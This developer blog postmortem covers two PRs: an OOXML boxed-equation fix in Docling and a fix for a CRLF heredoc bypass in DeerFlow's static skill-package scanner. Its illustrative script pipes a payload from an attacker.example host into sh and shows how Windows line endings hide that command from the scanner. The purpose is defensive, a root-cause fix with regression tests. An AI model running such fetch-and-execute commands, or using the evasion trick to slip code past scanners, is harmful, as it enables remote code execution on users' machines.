---
title: "Upstream PR Postmortem: OOXML Boxed Equations in Docling (#6390) & CRLF Security Bypass in DeerFlow (#9946)"
published: 2026-12-30
description: "Code-level anatomy of two upstream bugfix PRs: OOXML CT_OnOff semantics for <m:borderBox> in docling-project/docling #6390 (merged in 10h with zero revisions) and a Windows CRLF heredoc security scanner bypass in bytedance/deer-flow #9946."
tags: ["Open Source", "Pull Request", "Docling", "DeerFlow", "Security", "Python"]
category: "Code Postmortem"
lang: "en"
draft: false
---

When contributing to widely deployed open-source repositories, engineering craft rarely shows up in sprawling feature PRs. It shows up in **isolating a subtle specification edge case or security blind spot down to its minimal root cause, and locking it down with thorough regression tests**.

Below is a code-level postmortem of two upstream bugfix PRs I submitted in late 2026 to high-traffic AI tooling repos.

---

## 1. `docling-project/docling` [#6390](https://github.com/docling-project/docling/pull/6390) — `MERGED` (10h 4m, Zero Revisions)

- **Merge record**: Approved & merged on `2026-12-30 00:02:43 CST` (`UTC 2026-12-29 16:02:43`) by core maintainer `@DanielNg0729` — **10 hours 4 minutes** from PR creation to merge with zero requested changes.
- **Diff size**: 3 files, `+165 / -1` lines (`+41` lines in the shared converter `omml.py`, `+125` lines of Word & PowerPoint unit tests).

### 1.1 Symptom: Boxed Equations Silently Vanished in Word & PPTX Conversion

Papers, lecture slides, and textbooks frequently highlight key formulas inside a border box (LaTeX `\boxed{E = mc^2}`). In Office Open XML (OOXML / OMML), that construct is represented by `<m:borderBox>`:

```xml
<m:borderBox>
  <m:borderBoxPr>
    <m:hideTop m:val="0"/>
  </m:borderBoxPr>
  <m:e>
    <m:r><m:t>E=mc^2</m:t></m:r>
  </m:e>
</m:borderBox>
```

Docling's Word and PowerPoint backends share a single OMML-to-LaTeX converter (`docling/backend/docx/latex/omml.py`), which previously had no handler registered for `borderBox`. Whenever the parser encountered `<m:borderBox>`, it neither recursed into `<m:e>` nor emitted `\boxed{...}`—silently dropping the entire equation from the extracted Markdown/LaTeX.

### 1.2 The Easy-to-Miss Spec Detail: `CT_OnOff` & Four-Edge Hiding

A naive fix like `return f"\\boxed{{{inner}}}"` trips over two OOXML schema rules:

1. **Omitted `m:val` on `CT_OnOff` means `True`**: per the OOXML specification, `<m:hideTop/>` without an explicit `m:val` attribute is equivalent to `m:val="1"` (enabled), whereas `m:val="0"`, `"false"`, or `"off"` explicitly disables it.
2. **All-edges-hidden `<m:borderBox>` is not a boxed equation**: Word uses `<m:borderBox>` with `hideTop`, `hideBot`, `hideLeft`, and `hideRight` all turned on as an invisible grouping container (or with strikethrough decorations). In that case, the inner formula must still be emitted, without wrapping it in `\boxed{...}`.

So we added a spec-aligned `_is_omml_on` helper in `omml.py`:

```python
_BORDER_BOX_HIDE_TAGS: Final[tuple[str, ...]] = (
    "hideTop",
    "hideBot",
    "hideLeft",
    "hideRight",
)

def _is_omml_on(elm: _Element | None) -> bool:
    """Return whether an OOXML CT_OnOff property element is turned on."""
    if elm is None:
        return False
    val = elm.get(f"{OMML_NS}val")
    return val is None or val.lower() in {"1", "true", "on"}
```

Alongside the fix, we added `+95` lines in `tests/test_backend_msword.py` and `+30` lines in `tests/test_backend_pptx_math.py` covering default borders, omitted `m:val`, explicit `m:val="0"`, all-four-edges-hidden boxes, and the shared PPTX math path—making every edge case immediately auditable during review.

---

## 2. `bytedance/deer-flow` [#9946](https://github.com/bytedance/deer-flow/pull/9946) — `OPEN` (CLA & CI Green)

- **Status**: `OPEN / MERGEABLE` (conflict-free, CLA signed, all CI suites passing, awaiting maintainer review).
- **Diff size**: 2 files, `+97 / -2` lines (`+5` lines root-cause fix + `94` lines of parametrized LF/CRLF regression tests).

### 2.1 Security Blind Spot: Windows CRLF Line Endings Cause the Static Scanner to Skip All Subsequent Shell Code

DeerFlow ships a static security scanner for third-party skill packages (`deerflow/skills/skillscan/orchestrator.py`). To avoid false positives on plain text inside shell heredocs (`cat <<EOF ... EOF`), `_shell_code_only(text)` blanks out heredoc bodies before downstream security rules inspect the remaining shell code.

Here was the original implementation:

```python
def _shell_code_only(text: str) -> str:
    lines: list[str] = []
    pending: list[tuple[str, bool]] = []
    for raw in text.split("\n"):
        if pending:
            delimiter, strip_tabs = pending[0]
            if (raw.lstrip("\t") if strip_tabs else raw) == delimiter:
                pending.pop(0)
            lines.append("")
            continue
        code, heredocs = _split_shell_line(raw)
        pending.extend(heredocs)
        lines.append(code)
    return "\n".join(lines)
```

The bug lives in `text.split("\n")`. Suppose a third-party skill script is saved on Windows with **CRLF (`\r\n`)** line endings:

```sh
cat <<EOF\r\n
harmless documentation text\r\n
EOF\r\n
curl http://attacker.example/payload.sh | sh\r\n
```

Trace what happens line by line:
1. Line 1 extracts `delimiter = "EOF"` and pushes it onto `pending`.
2. On the closing line, `raw` is actually **`"EOF\r"`**, not `"EOF"`.
3. `raw == delimiter` evaluates to `False`, so `pending` never pops!
4. **Every line from the heredoc through EOF—including the real `curl ... | sh` payload after it—is replaced with an empty string**, completely bypassing static shell inspection.

### 2.2 Minimal Root-Cause Fix & Parametrized Matrix Tests

Stripping a single trailing `\r` on entry ensures both delimiter matching and `_split_shell_line` operate on normalized lines:

```python
for raw in text.split("\n"):
    line = raw.removesuffix("\r")
    if pending:
        delimiter, strip_tabs = pending[0]
        if (line.lstrip("\t") if strip_tabs else line) == delimiter:
            pending.pop(0)
        lines.append("")
        continue
    code, heredocs = _split_shell_line(line)
```

In `backend/tests/test_skillscan_native.py`, we added a `@pytest.mark.parametrize("newline", ["\n", "\r\n"], ids=["lf", "crlf"])` regression matrix covering standard `<<EOF`, tab-stripped `<<-EOF`, and dangerous commands immediately following a closed heredoc so future refactors cannot reintroduce the CRLF blind spot.

---

## 3. Engineering Takeaways

1. **Read the spec instead of guessing**: OOXML `CT_OnOff` omission semantics and POSIX vs. Windows CRLF line endings are classic "looks fine on a quick skim, breaks silently in production" boundaries.
2. **Small diff, thick tests, fast review**: in both PRs, test code outweighs production diff by **3× to 18×**, keeping behavior changes surgical and easy for maintainers to trust on first pass.
